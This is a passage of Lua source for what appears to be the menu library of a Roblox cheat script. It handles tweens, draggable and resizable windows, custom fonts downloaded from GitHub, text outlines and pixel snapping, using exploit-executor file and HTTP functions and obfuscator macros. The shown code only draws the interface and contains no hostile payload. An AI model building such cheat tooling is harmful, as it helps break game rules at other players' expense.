        writefile(Library.Folders.Assets .. "/Icon_" .. Name .. ".png", Data)
    end

    local Tween = { } do
        Tween.__index = Tween

        Tween.Create = function(self, Item, Info, Goal, IsRawItem)
            Item = IsRawItem and Item or Item.Instance
            Info = Info or TweenInfo.new(Library.Tween.Time, Library.Tween.Style, Library.Tween.Direction)

            local NewTween = {
                Tween = TweenService:Create(Item, Info, Goal),
                Info = Info,
                Goal = Goal,
                Item = Item
            }

            NewTween.Tween:Play()

            setmetatable(NewTween, Tween)

            return NewTween
        end

        Tween.GetProperty = function(self, Item)
            Item = Item or self.Item

            if Item:IsA("Frame") then
                return { "BackgroundTransparency" }
            elseif Item:IsA("TextLabel") or Item:IsA("TextButton") then
                return { "TextTransparency", "BackgroundTransparency" }
            elseif Item:IsA("ImageLabel") or Item:IsA("ImageButton") then
                return { "BackgroundTransparency", "ImageTransparency" }
            elseif Item:IsA("ScrollingFrame") then
                return { "BackgroundTransparency", "ScrollBarImageTransparency" }
            elseif Item:IsA("TextBox") then
                return { "TextTransparency", "BackgroundTransparency" }
            elseif Item:IsA("UIStroke") then
                return { "Transparency" }
            end
        end

        Tween.FadeItem = function(self, Item, Property, Visibility, Speed)
            local Item = Item or self.Item

            local OldTransparency = Item[Property]
            Item[Property] = Visibility and 1 or OldTransparency

            local NewTween = Tween:Create(Item, TweenInfo.new(Speed or Library.Tween.Time, Library.Tween.Style, Library.Tween.Direction), {
                [Property] = Visibility and OldTransparency or 1
            }, true)

            Library:Connect(NewTween.Tween.Completed, function()
                if not Visibility then
                    task.wait()
                    Item[Property] = OldTransparency
                end
            end)

            return NewTween
        end

        Tween.Get = function(self)
            if not self.Tween then
                return
            end

            return self.Tween, self.Info, self.Goal
        end

        Tween.Pause = function(self)
            if not self.Tween then
                return
            end

            self.Tween:Pause()
        end

        Tween.Play = function(self)
            if not self.Tween then
                return
            end

            self.Tween:Play()
        end

        Tween.Clean = function(self)
            if not self.Tween then
                return
            end

            Tween:Pause()
            self = nil
        end
    end

    local Instances = { } do
        Instances.__index = Instances

        Instances.Create = function(self, Class, Properties)
            local NewItem = {
                Instance = InstanceNew(Class),
                Properties = Properties,
                Class = Class
            }

            setmetatable(NewItem, Instances)

            for Property, Value in NewItem.Properties do
                if Property == "Theme" then
                    continue
                end

                NewItem.Instance[Property] = Value
            end

            local SizeDelta = (Library.UIFontSizeDelta and Library.UIFontSizeDelta[Library.UIFontName] or 0) + (Library.UIFontExtraSize or 0)
            if SizeDelta ~= 0 and Library.MenuFont and NewItem.Properties.FontFace
                and NewItem.Properties.FontFace.Family == Library.MenuFont.Family and NewItem.Instance.TextSize then
                NewItem.Instance.TextSize = NewItem.Instance.TextSize + SizeDelta
            end

            if (Class == "TextLabel" or Class == "TextButton" or Class == "TextBox")
                and NewItem.Properties.FontFace and NewItem.Properties.Position and Library.ApplyTextShift
                and Library.MenuFont and NewItem.Properties.FontFace == Library.MenuFont then
                local Pos = NewItem.Properties.Position
                local Hack = Pos.Y.Offset == -2 and (Pos.Y.Scale == 0 or Pos.Y.Scale == 0.5)
                local ScaleHack = Pos.Y.Offset == 0 and math.abs(Pos.Y.Scale - 0.4167) < 0.001

                if Hack or ScaleHack then
                    local Data = {Scale = Pos.Y.Scale, Offset = Pos.Y.Offset, ScaleHack = ScaleHack}
                    Library.TextShiftObjects[NewItem.Instance] = Data
                    Library:ApplyTextShift(NewItem.Instance, Data)
                end
            end

            if NewItem.Properties.Theme then
                Library:AddToTheme(NewItem, NewItem.Properties.Theme)
            end

            if Class == "TextLabel" or Class == "TextButton" or Class == "TextBox" then
                local Inst = NewItem.Instance
                local StrokeTransparency = NewItem.Properties.TextStrokeTransparency
                if StrokeTransparency and StrokeTransparency < 1 and Library.AddTextOutline then
                    Library:AddTextOutline(Inst, StrokeTransparency)
                end

                local Snapping = false
                local Applied = {X = 0, Y = 0}
                Library.SnapState[Inst] = Applied
                local Base = Inst.Position
                local LastSet = Base

                local SnapFn = function()
                    if Snapping then return end
                    local Parent = Inst.Parent
                    if not Parent or not Parent:IsA("GuiBase2d") or Parent:FindFirstChildOfClass("UIListLayout") or Parent:FindFirstChildOfClass("UIGridLayout") then
                        return
                    end

                    local PS = Parent.AbsoluteSize
                    if PS.X < 1 or PS.Y < 1 then
                        return
                    end

                    local Pos = Inst.Position
                    if Pos.X.Offset ~= LastSet.X.Offset or Pos.Y.Offset ~= LastSet.Y.Offset
                        or math.abs(Pos.X.Scale - LastSet.X.Scale) > 0.00001 or math.abs(Pos.Y.Scale - LastSet.Y.Scale) > 0.00001 then

                        Base = Pos
                        LastSet = Pos
                    end

                    local AX, AY = (Pos.X.Scale - Base.X.Scale) * PS.X, (Pos.Y.Scale - Base.Y.Scale) * PS.Y
                    local Abs = Inst.AbsolutePosition
                    local RawX, RawY = Abs.X - AX, Abs.Y - AY
                    local DX, DY = MathFloor(RawX + 0.5) - RawX, MathFloor(RawY + 0.5) - RawY

                    if math.abs(DX - AX) > 0.01 or math.abs(DY - AY) > 0.01 then
                        Snapping = true
                        local New = UDim2.new(Base.X.Scale + DX / PS.X, Base.X.Offset, Base.Y.Scale + DY / PS.Y, Base.Y.Offset)
                        LastSet = New
                        Inst.Position = New
                        Applied.X, Applied.Y = DX, DY
                        Snapping = false
                    end
                end

                if Library.PixelSnap then
                    Library.SnapFns[Inst] = SnapFn
                    Library.SnapDirty[Inst] = true
                end
            end

            return NewItem
        end

        Instances.FadeItem = function(self, Visibility, Speed)
            local Item = self.Instance

            if Visibility == true then
                Item.Visible = true
            end

            local Descendants = Item:GetDescendants()
            TableInsert(Descendants, Item)

            local NewTween

            for Index, Value in Descendants do
                local TransparencyProperty = Tween:GetProperty(Value)

                if not TransparencyProperty then
                    continue
                end

                if type(TransparencyProperty) == "table" then
                    for _, Property in TransparencyProperty do
                        NewTween = Tween:FadeItem(Value, Property, not Visibility, Speed)
                    end
                else
                    NewTween = Tween:FadeItem(Value, TransparencyProperty, not Visibility, Speed)
                end
            end
        end

        Instances.AddToTheme = function(self, Properties)
            if not self.Instance then
                return
            end

            Library:AddToTheme(self, Properties)
            return self
        end

        Instances.ChangeItemTheme = function(self, Properties)
            if not self.Instance then
                return
            end

            Library:ChangeItemTheme(self, Properties)
        end

        Instances.Connect = function(self, Event, Callback, Name)
            if not self.Instance then
                return
            end

            if not self.Instance[Event] then
                return
            end

            return Library:Connect(self.Instance[Event], Callback, Name)
        end

        Instances.Tween = function(self, Info, Goal)
            if not self.Instance then
                return
            end

            return Tween:Create(self, Info, Goal)
        end

        Instances.Disconnect = function(self, Name)
            if not self.Instance then
                return
            end

            return Library:Disconnect(Name)
        end

        Instances.Clean = function(self)
            if not self.Instance then
                return
            end

            self.Instance:Destroy()
            self = nil
        end

        local MakeEdges = function(Gui, Thickness, OnBegin, Sides)
            local Edges = { }

            local Definitions = {
                {"L", UDim2New(0, 0, 0, 0), UDim2New(0, Thickness, 1, 0)},
                {"R", UDim2New(1, -Thickness, 0, 0), UDim2New(0, Thickness, 1, 0)},
                {"T", UDim2New(0, 0, 0, 0), UDim2New(1, 0, 0, Thickness)},
                {"B", UDim2New(0, 0, 1, -Thickness), UDim2New(1, 0, 0, Thickness)}
            }

            for Index, Definition in Definitions do
                local Side = Definition[1]

                if Sides and not TableFind(Sides, Side) then
                    continue
                end

                local Button = Instances:Create("TextButton", {
                    Name = "\0",
                    Position = Definition[2],
                    Size = Definition[3],
                    BackgroundColor3 = FromRGB(166, 147, 243),
                    BackgroundTransparency = 1,
                    Text = "",
                    BorderSizePixel = 0,
                    AutoButtonColor = false,
                    Parent = Gui,
                    ZIndex = 99999,
                })  Button:AddToTheme({BackgroundColor3 = "Accent"})

                Button:Connect("InputBegan", function(Input)
                    if Input.UserInputType == Enum.UserInputType.MouseButton1 then
                        OnBegin(Side)
                    end
                end)

                TableInsert(Edges, {Button = Button, Side = Side})
            end

            return function(ActiveSide)
                for Index, Value in Edges do
                    Value.Button.Instance.BackgroundTransparency = (ActiveSide and Value.Side == ActiveSide) and 0 or 1
                end
            end
        end

        Instances.MakeDraggable = function(self)
            if not self.Instance then
                return
            end

            local Gui = self.Instance

            local Active = nil
            local Connection = nil
            local StartPointer = Vector2New(0, 0)
            local StartPosition = Gui.Position
            local StartAbsolute = Vector2New(0, 0)

            local GetPointer = function(Input)
                if Input.UserInputType == Enum.UserInputType.Touch then
                    return Vector2New(Input.Position.X, Input.Position.Y)
                end

                return UserInputService:GetMouseLocation()
            end

            local Stop = function()
                if Connection then
                    Connection:Disconnect()
                    Connection = nil
                end

                Active = nil
            end

            local Step = function()
                local Input = Active

                if not Input or not Gui.Parent or Gui:GetAttribute("PandoraResizing") then
                    Stop()
                    return
                end

                local Ended = Input.UserInputState == Enum.UserInputState.End
                if Input.UserInputType == Enum.UserInputType.MouseButton1 then
                    Ended = Ended or not UserInputService:IsMouseButtonPressed(Enum.UserInputType.MouseButton1)
                end

                if Ended then
                    Stop()
                    return
                end

                local Delta = GetPointer(Input) - StartPointer

                local Parent = Gui.Parent
                if Parent:IsA("GuiBase2d") then
                    local Min = Parent.AbsolutePosition
                    local Max = Min + Parent.AbsoluteSize - Gui.AbsoluteSize
                    local Desired = StartAbsolute + Delta

                    Delta = Vector2New(
                        MathClamp(Desired.X, Min.X, math.max(Min.X, Max.X)),
                        MathClamp(Desired.Y, Min.Y, math.max(Min.Y, Max.Y))
                    ) - StartAbsolute
                end

                if Delta.Magnitude > 2 and Library.HoldTextStrokes then
                    Library:HoldTextStrokes()
                end

                Gui.Position = UDim2New(
                    StartPosition.X.Scale, StartPosition.X.Offset + MathFloor(Delta.X + 0.5),
                    StartPosition.Y.Scale, StartPosition.Y.Offset + MathFloor(Delta.Y + 0.5)
                )
            end

            self:Connect("InputBegan", function(Input)
                if Input.UserInputType ~= Enum.UserInputType.MouseButton1 and Input.UserInputType ~= Enum.UserInputType.Touch then
                    return
                end

                if Gui:GetAttribute("PandoraResizing") then
                    return
                end

                Stop()

                Active = Input
                StartPointer = GetPointer(Input)
                StartPosition = Gui.Position
                StartAbsolute = Gui.AbsolutePosition

                Connection = RunService.RenderStepped:Connect(Step)
            end)
        end

        Instances.MakeResizeable = function(self, Minimum, Maximum, Options)
            if not self.Instance then
                return
            end

            local Gui = self.Instance
            Minimum = Minimum or Vector2New(100, 100)
            Maximum = Maximum or Vector2New(9999, 9999)
            Options = Options or { }

            local Resizing = false
            local CurrentSide = nil

            local StartMouse = Vector2New(0, 0)
            local StartPosition = Gui.Position
            local StartUDim = Gui.Size
            local StartSize = Vector2New(0, 0)

            local Highlight

            local Stop = function()
                if not Resizing then
                    return
                end

                Resizing = false
                CurrentSide = nil
                Gui:SetAttribute("PandoraResizing", false)
                Highlight(nil)
            end

            local BeginResizing = function(Side)
                if Resizing then
                    return
                end

                if not Options.AutoHeight and Gui.AutomaticSize ~= Enum.AutomaticSize.None then
                    local Absolute = Gui.AbsoluteSize
                    Gui.AutomaticSize = Enum.AutomaticSize.None
                    Gui.Size = UDim2FromOffset(Absolute.X, Absolute.Y)
                end

                StartUDim = Gui.Size
                StartPosition = Gui.Position
                StartMouse = UserInputService:GetMouseLocation()

                local Absolute = Gui.AbsoluteSize
                StartSize = Vector2New(
                    StartUDim.X.Scale == 0 and StartUDim.X.Offset or Absolute.X,
                    StartUDim.Y.Scale == 0 and StartUDim.Y.Offset or Absolute.Y
                )

                Resizing = true
                CurrentSide = Side
                Gui:SetAttribute("PandoraResizing", true)

                Highlight(Side)
            end

            Highlight = MakeEdges(Gui, Options.Thickness or 2, BeginResizing, Options.Sides)

            Library:Connect(UserInputService.InputEnded, function(Input)
                if Input.UserInputType == Enum.UserInputType.MouseButton1 then
                    Stop()
                end
            end)

            Library:Connect(RunService.RenderStepped, function()
                LPH_ATTRIBUTES(VM(NONE))
                if not Resizing or not CurrentSide then
                    return
                end

                if not UserInputService:IsMouseButtonPressed(Enum.UserInputType.MouseButton1) then
                    Stop()
                    return
                end

                if Library.HoldTextStrokes then
                    Library:HoldTextStrokes()
                end

                local Horizontal = CurrentSide == "L" or CurrentSide == "R"

                if not Horizontal and Options.AutoHeight then
                    return
                end

                local MouseLocation = UserInputService:GetMouseLocation()
                local dx = MouseLocation.X - StartMouse.X
                local dy = MouseLocation.Y - StartMouse.Y

                local Camera = Workspace.CurrentCamera
                local Screen = Camera and Camera.ViewportSize or Vector2New(9999, 9999)

                local Anchor = Gui.AnchorPoint
                local SizeX, SizeY = StartUDim.X, StartUDim.Y
                local px, py = 0, 0

                if Horizontal then
                    local Low = math.min(Minimum.X, StartSize.X)
                    local High = math.max(math.min(Maximum.X, Screen.X), StartSize.X)

                    local w = CurrentSide == "L" and (StartSize.X - dx) or (StartSize.X + dx)
                    w = MathClamp(w, Low, High)

                    local dw = w - StartSize.X
                    SizeX = UDimNew(0, w)

                    if CurrentSide == "L" then
                        px = -dw * (1 - Anchor.X)
                    else
                        px = dw * Anchor.X
                    end
                else
                    local Low = math.min(Minimum.Y, StartSize.Y)
                    local High = math.max(math.min(Maximum.Y, Screen.Y), StartSize.Y)

                    local h = CurrentSide == "T" and (StartSize.Y - dy) or (StartSize.Y + dy)
                    h = MathClamp(h, Low, High)

                    local dh = h - StartSize.Y
                    SizeY = UDimNew(0, h)

                    if CurrentSide == "T" then
                        py = -dh * (1 - Anchor.Y)
                    else
                        py = dh * Anchor.Y
                    end
                end

                Gui.Size = UDim2New(SizeX.Scale, SizeX.Offset, SizeY.Scale, SizeY.Offset)
                Gui.Position = UDim2New(
                    StartPosition.X.Scale, StartPosition.X.Offset + px,
                    StartPosition.Y.Scale, StartPosition.Y.Offset + py
                )
            end)
        end

        Instances.OnHover = function(self, Function)
            if not self.Instance then
                return
            end

            return Library:Connect(self.Instance.MouseEnter, Function)
        end

        Instances.OnHoverLeave = function(self, Function)
            if not self.Instance then
                return
            end

            return Library:Connect(self.Instance.MouseLeave, Function)
        end
    end

    local CustomFont = { } do
        local ValidTtf = function(Path)
            if not isfile(Path) then
                return false
            end

            local Ok, Raw = pcall(readfile, Path)
            if not Ok or type(Raw) ~= "string" or #Raw < 1000 then
                return false
            end

            local Head = Raw:sub(1, 4)
            return Head == "\0\1\0\0" or Head == "OTTO" or Head == "true" or Head == "ttcf"
        end

        function CustomFont:New(Name, Weight, Style, Data)
            local TtfPath = `{Library.Folders.Fonts}/{Data.Id}.ttf`
            local FontPath = `{Library.Folders.Fonts}/{Data.Id}.font`

            if not ValidTtf(TtfPath) then
                for Attempt = 1, 3 do
                    local Ok, Raw = pcall(__pcx_httpget, Data.Url)
                    if Ok and type(Raw) == "string" and #Raw > 1000 then
                        pcall(writefile, TtfPath, Raw)
                        if ValidTtf(TtfPath) then
                            break
                        end
                    end
                    task.wait(0.25 * Attempt)
                end
            end

            if not ValidTtf(TtfPath) then
                warn("[pchaxx13] could not load font " .. Name .. ", using a fallback font")
                return Font.fromEnum(Enum.Font.Code)
            end

            local FontData = {
                name = Name,
                faces = {
                    {
                        name = Name,
                        weight = Weight,
                        style = Style,
                        assetId = getcustomasset(TtfPath)
                    }
                }
            }

            writefile(FontPath, HttpService:JSONEncode(FontData))
            return Font.new(getcustomasset(FontPath))
        end

        local Tahoma = CustomFont:New("Tahoma", 400, "normal", {
            Id = "Tahoma",
            Url = "https://github.com/i77lhm/storage/raw/refs/heads/main/fonts/tahoma_bold.ttf"
        })

        local ProggyClean = CustomFont:New("ProggyClean", 400, "normal", {
            Id = "ProggyClean",
            Url = "https://github.com/i77lhm/storage/raw/refs/heads/main/fonts/ProggyClean.ttf"
        })

        Library.Fonts = {
            Tahoma = Tahoma,
            ProggyTiny = Tahoma,
            ProggyClean = ProggyClean
        }

        Library.SubFont = ProggyClean
        Library.Font = ProggyClean
        Library.MenuFont = ProggyClean
        Library.TitleFont = Tahoma

        Library.TextOutlines = setmetatable({ }, {__mode = "k"})

        Library.RefreshText = function(self)
            local Unused = Library.UnusedHolder and Library.UnusedHolder.Instance

            for Inst in Library.SnapFns do
                if not Inst.Parent then
                    Library.SnapFns[Inst] = nil
                    Library.SnapDirty[Inst] = nil
                elseif not (Unused and Inst:IsDescendantOf(Unused)) then
                    Library.SnapDirty[Inst] = true
                end
            end
        end

        Library.QueueRefreshText = function(self)
            Library.RefreshToken = (Library.RefreshToken or 0) + 1
            local Token = Library.RefreshToken

            for _, Delay in {0.05, 0.6} do
                task.delay(Delay, function()
                    if Token == Library.RefreshToken then
                        Library:RefreshText()
                    end
                end)
            end
        end

        Library.SetTextStrokes = function(self, Enabled)
            if Enabled then
                for Stroke in Library.HiddenStrokes do
                    if Stroke.Parent then
                        Stroke.Enabled = true
                    end
                    Library.HiddenStrokes[Stroke] = nil
                end

                Library.StrokesOff = false
                return
            end

            if Library.StrokesOff or not Library.Holder then
                return
            end

            Library.StrokesOff = true

            for _, Object in Library.Holder.Instance:GetDescendants() do
                if Object:IsA("UIStroke") and Object.Enabled and Object.ApplyStrokeMode == Enum.ApplyStrokeMode.Contextual then
                    local Parent = Object.Parent
                    if Parent and (Parent:IsA("TextLabel") or Parent:IsA("TextButton") or Parent:IsA("TextBox")) then
                        Object.Enabled = false
                        Library.HiddenStrokes[Object] = true
                    end
                end
            end
        end

        -- FIX: text outlines (titles / buttons) used to be disabled while dragging or resizing the UI.
        -- They are now NEVER hidden. For the old behaviour set: Library.HideStrokesWhileMoving = true
        --
        -- Library:RestoreStrokes() re-enables every text outline and re-creates missing ones.
        -- It runs every frame while dragging/resizing (see HoldTextStrokes) and twice per second otherwise.
        -- PERF FIX: the full GetDescendants() scan of the whole UI used to run twice per second, which caused
        -- a visible hitch every 0.5s. Nothing disables strokes anymore (HideStrokesWhileMoving = false), so the
        -- periodic call is now light (only Library.TextOutlines). Pass Full = true to force the old full scan.
        Library.RestoreStrokes = function(self, Full)
            if Library.HideStrokesWhileMoving or not Library.Holder then return end
            if Full then
                local Holders = {Library.Holder, Library.UnusedHolder}
                for _, Holder in Holders do
                    if not Holder or not Holder.Instance then continue end
                    for _, Object in Holder.Instance:GetDescendants() do
                        if Object:IsA("UIStroke") then
                            local P = Object.Parent
                            if P and (P:IsA("TextLabel") or P:IsA("TextButton") or P:IsA("TextBox")) and not Object.Enabled then
                                Object.Enabled = true
                            end
                        end
                    end
                end
            end
            for Label, Stroke in Library.TextOutlines do
                if Label.Parent and (not Stroke.Parent or Stroke.Parent ~= Label) then
                    Stroke.Parent = Label
                end
                if Stroke.Parent and not Stroke.Enabled then
                    Stroke.Enabled = true
                end
            end
        end

        Library.HideStrokesWhileMoving = false
        Library.HoldTextStrokes = function(self)
            if not Library.HideStrokesWhileMoving then
                if Library.StrokesOff then
                    Library:SetTextStrokes(true) -- in case any outline was left hidden
                end
                if Library.RestoreStrokes and os.clock() - (Library.LastStrokeRestore or 0) > 0.1 then
                    Library.LastStrokeRestore = os.clock()
                    Library:RestoreStrokes()
                end
                return
            end

            Library.StrokesOffUntil = os.clock() + 0.25
            if not Library.StrokesOff then
                Library:SetTextStrokes(false)
            end
        end

        local SnapWorker = {Name = "snap_worker", Connection = nil}
        TableInsert(Library.Connections, SnapWorker)
        SnapWorker.Connection = RunService.Heartbeat:Connect(function()
            if Library.StrokesOff and os.clock() > Library.StrokesOffUntil then
                Library:SetTextStrokes(true)
            end

            if os.clock() - (Library.LastStrokeRestore or 0) > 0.5 then
                Library.LastStrokeRestore = os.clock()
                pcall(function() Library:RestoreStrokes(false) end)
            end

            if next(Library.SnapDirty) == nil and not Library.SnapPendingAll and next(Library.Deferred) == nil then
                return
            end

            if os.clock() - Library.LastInteract < 0.2 then
                return
            end

            local Flushed = 0
            for Fn in Library.Deferred do
                Library.Deferred[Fn] = nil
                pcall(Fn)

                Flushed += 1
                if Flushed >= 80 then
                    return
                end
            end

            if Library.SnapPendingAll then
                Library.SnapPendingAll = false
                Library:RefreshText()
            end

            local Unused = Library.UnusedHolder and Library.UnusedHolder.Instance
            local Count = 0

            for Inst in Library.SnapDirty do
                Library.SnapDirty[Inst] = nil

                local Fn = Library.SnapFns[Inst]
                if Fn and Inst.Parent and not (Unused and Inst:IsDescendantOf(Unused)) then
                    pcall(Fn)
                end

                Count += 1
                if Count >= 120 then
                    break
                end
            end
        end)

        Library.AddTextOutline = function(self, Label, Transparency)
            Transparency = Transparency or 0.35
            Label.TextStrokeTransparency = 1

            local Stroke = Library.TextOutlines[Label]
            if not Stroke or not Stroke.Parent then
                Stroke = Instance.new("UIStroke")
                Stroke.Name = "\0"
                Stroke.ApplyStrokeMode = Enum.ApplyStrokeMode.Contextual
                Stroke.LineJoinMode = Enum.LineJoinMode.Miter
                Stroke.Thickness = 1
                Stroke.Color = Color3.fromRGB(0, 0, 0)
                Stroke.Parent = Label
                Library.TextOutlines[Label] = Stroke

                -- Guard: if anything disables this outline (drag / resize / font refresh), turn it back on.
                Stroke:GetPropertyChangedSignal("Enabled"):Connect(function()
                    if not Stroke.Enabled and not Library.HideStrokesWhileMoving then
                        Stroke.Enabled = true
                    end
                end)
            end

            Stroke.Transparency = Transparency
            return Stroke
        end

        Library.UbuntuBoldFont = Font.new("rbxasset://fonts/families/Ubuntu.json", Enum.FontWeight.Bold)
        Library.SectionTitleFont = Tahoma

        Library.PixelCenter = function(self, Obj, YOffset)
            Obj.TextXAlignment = Enum.TextXAlignment.Left
            Obj.TextYAlignment = Enum.TextYAlignment.Top

            local Pad = Instance.new("UIPadding")
            Pad.Parent = Obj

            local Update = function()
                local Bounds, Size = Obj.TextBounds, Obj.AbsoluteSize
                local Shift = YOffset
                if Shift == nil then
                    Shift = (Library.UIFontTextShift and Library.UIFontTextShift[Library.UIFontName] or 0) - 1
                end
                Pad.PaddingLeft = UDim.new(0, math.max(math.floor((Size.X - Bounds.X) / 2), 0))
                Pad.PaddingTop = UDim.new(0, math.max(math.floor((Size.Y - Bounds.Y) / 2) + Shift, 0))
            end

            Obj:GetPropertyChangedSignal("AbsoluteSize"):Connect(Update)
            Obj:GetPropertyChangedSignal("TextBounds"):Connect(Update)
            Obj:GetPropertyChangedSignal("FontFace"):Connect(Update)
            Obj:GetPropertyChangedSignal("Text"):Connect(Update)
            Update()
        end

        Library.Embolden = function(self, Obj)
            if not Obj or Obj:GetAttribute("Embolden") then
                return
            end
            Obj:SetAttribute("Embolden", true)

            local Copy = Instance.new("TextLabel")
            Copy.Name = "\0"
            Copy.BackgroundTransparency = 1
            Copy.BorderSizePixel = 0
            Copy.Size = UDim2.new(1, 0, 1, 0)
            Copy.Position = UDim2.new(0, 1, 0, 0)
            Copy.RichText = false

            local Sync = function()
                Copy.Text = Obj.Text
                Copy.FontFace = Obj.FontFace
                Copy.TextSize = Obj.TextSize
                Copy.TextColor3 = Obj.TextColor3
                Copy.TextTransparency = Obj.TextTransparency
                Copy.TextXAlignment = Obj.TextXAlignment
                Copy.TextYAlignment = Obj.TextYAlignment
            end

            for _, Property in {"Text", "FontFace", "TextSize", "TextColor3", "TextTransparency", "TextXAlignment", "TextYAlignment"} do
                Obj:GetPropertyChangedSignal(Property):Connect(Sync)
            end

            for _, Child in Obj:GetChildren() do
                if Child:IsA("UIGradient") then
                    Child:Clone().Parent = Copy
                end
            end

            Sync()
            Copy.Parent = Obj
        end

        Library.TitleFontName = "Tahoma Bold"
        Library.TitleFontNames = { "Tahoma Bold", "Ubuntu Bold", "Ubuntu", "Proggy Clean", "Monocraft", "Pixel Arial", "Zekton" }

        Library.GetTitleFont = function(self, Name)
            if Name == "Tahoma Bold" then
                return Tahoma
            elseif Name == "Ubuntu Bold" then
                return Library.UbuntuBoldFont
            end

            return Library:GetUIFont(Name)
        end

        Library.UIFontUrls = {
            ["Monocraft"] = "https://raw.githubusercontent.com/smi9/UnnamedCheats/refs/heads/main/Monocraft",
            ["Smallest Pixel-7"] = "https://github.com/i77lhm/storage/raw/refs/heads/main/fonts/smallest_pixel-7.ttf",
            ["Pixel Arial"] = "https://github.com/smi9/UnnamedCheats/raw/refs/heads/main/PixelArial.TTF",
            ["Arial"] = "https://raw.githubusercontent.com/smi9/UnnamedCheats/refs/heads/main/Arial.ttf",
            ["Tahoma Bold"] = "https://github.com/i77lhm/storage/raw/refs/heads/main/fonts/tahoma_bold.ttf",
            ["Proggy Clean 2"] = "https://raw.githubusercontent.com/smi9/UnnamedCheats/refs/heads/main/ProggyClean.ttf"
        }
        Library.UIFontNames = { "Proggy Clean", "Monocraft", "Zekton", "Pixel Arial", "Tahoma Bold", "Proggy Clean 2", "Ubuntu" }

        Library.UIFontLocal = { ["Zekton"] = true }

        Library.UIFontBase64 = { ["Monocraft"] = true }

        Library.UIFontSizeDelta = { ["Monocraft"] = -1 }
        Library.UIFontCache = {
            ["Proggy Clean"] = ProggyClean,
            ["Ubuntu"] = Font.fromEnum(Enum.Font.Ubuntu)
        }
        Library.UIFontName = "Proggy Clean"

        Library.UIFontTextShift = { ["Proggy Clean"] = 1, ["Ubuntu"] = 1, ["Pixel Arial"] = 2 }

        Library.ApplyTextShift = function(self, Object, Data)
            local Shift = Library.UIFontTextShift[Library.UIFontName] or 0
            local Extra = Library.UITextExtraShift or 1
            local Position = Object.Position
            local Scale, Offset = Data.Scale, Data.Offset + Shift + Extra

            if Data.ScaleHack then
                Scale = Shift > 0 and 0.5 or Data.Scale
                Offset = Data.Offset + Extra
            end

            Object.Position = UDim2New(Position.X.Scale, Position.X.Offset, Scale, Offset)

            local Snap = Library.SnapState[Object]
            if Snap then
                Snap.Y = 0
            end
        end

        -- FIX: texto de toggles sin "salto de 1px" al agrandar/escalar la ventana.
        -- Antes: AnchorPoint 0.5 + Position Y Scale 0.5 + TextYAlignment Center
        --        => posicion con decimales (6.5px) y Roblox redondeaba distinto segun el tamano.
        -- Ahora: anclado ARRIBA, Position solo en pixeles ENTEROS, alineacion Top, sin escala.
        --        Nada es fraccionario, asi que el texto ya no puede moverse.
        Library.PinToggleText = function(self, Label)
            local Apply = function()
                if not Label.Parent then
                    return
                end

                local Offset = math.floor((Library.ToggleTextOffset or 0) + 0.5)
                local Position = Label.Position

                if Label.AnchorPoint ~= Vector2New(0, 0) then
                    Label.AnchorPoint = Vector2New(0, 0)
                end

                if Position.X.Scale ~= 0 or Position.X.Offset ~= 17 or Position.Y.Scale ~= 0 or Position.Y.Offset ~= Offset then
                    Label.Position = UDim2New(0, 17, 0, Offset)
                end

                if Label.Size.Y.Scale ~= 0 or Label.Size.Y.Offset ~= 13 then
                    Label.Size = UDim2New(Label.Size.X.Scale, Label.Size.X.Offset, 0, 13)
                end

                if Label.TextYAlignment ~= Enum.TextYAlignment.Top then
                    Label.TextYAlignment = Enum.TextYAlignment.Top
                end
            end

            Library.ToggleTexts[Label] = Apply

            -- El pixel-snap tocaba la posicion con decimales: este label queda fuera.
            Library.SnapFns[Label] = nil
            Library.SnapDirty[Label] = nil

            Label:GetPropertyChangedSignal("FontFace"):Connect(Apply)
            Label:GetPropertyChangedSignal("TextSize"):Connect(Apply)
            Label:GetPropertyChangedSignal("TextYAlignment"):Connect(Apply)
            Label:GetPropertyChangedSignal("Position"):Connect(Apply)
            Label:GetPropertyChangedSignal("AnchorPoint"):Connect(Apply)
            Label.AncestryChanged:Connect(Apply)

            Apply()

            for _, Delay in {0, 0.3, 1, 2.5} do
                task.delay(Delay, Apply)
            end
        end

        -- PolSec bridge: the library cannot use PolSec_* macros (it is loaded by URL, so it is not protected).
        -- The protected script hands it a handler:  Library.LogHandler = Core.Event
        -- Afterwards, from the library:             Library:Log("Title", "text")
        Library.LogHandler = nil
        Library.Log = function(self, Title, Text)
            local Handler = Library.LogHandler
            if type(Handler) == "function" then
                pcall(Handler, Title, Text)
            end
        end

        Library.RepinToggleTexts = function(self)
            for Label, Apply in Library.ToggleTexts do
                if Label.Parent then
                    pcall(Apply)
                end
            end
        end

        local Base64Decode = function(Data)

            local Native = (crypt and crypt.base64decode) or (crypt and crypt.base64 and crypt.base64.decode)
                or base64decode or base64_decode or (base64 and base64.decode)
            if Native then
                local Ok, Out = pcall(Native, Data)
                if Ok and type(Out) == "string" and #Out > 1000 then
                    return Out
                end
            end

            Data = Data:gsub("[^%w%+/=]", "")
            local Alphabet = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/"
            local Lookup = { }
            for Index = 1, 64 do
                Lookup[Alphabet:byte(Index)] = Index - 1
            end

            local Length = #Data
            local Padding = 0
            if Data:sub(-2) == "==" then Padding = 2 elseif Data:sub(-1) == "=" then Padding = 1 end

            local Out = buffer.create((Length // 4) * 3)
            local Cursor = 0
            for Index = 1, Length, 4 do
                local A, B, C, D = Data:byte(Index, Index + 3)
                local N = (Lookup[A] or 0) * 262144 + (Lookup[B] or 0) * 4096 + (Lookup[C] or 0) * 64 + (Lookup[D] or 0)
                buffer.writeu8(Out, Cursor, N // 65536)
                buffer.writeu8(Out, Cursor + 1, (N // 256) % 256)
                buffer.writeu8(Out, Cursor + 2, N % 256)
                Cursor += 3
            end

            return buffer.readstring(Out, 0, Cursor - Padding)
        end

        -- Monocraft corregida (t, l, i... alineadas a la rejilla de pixeles) y recortada a latin/cirilico
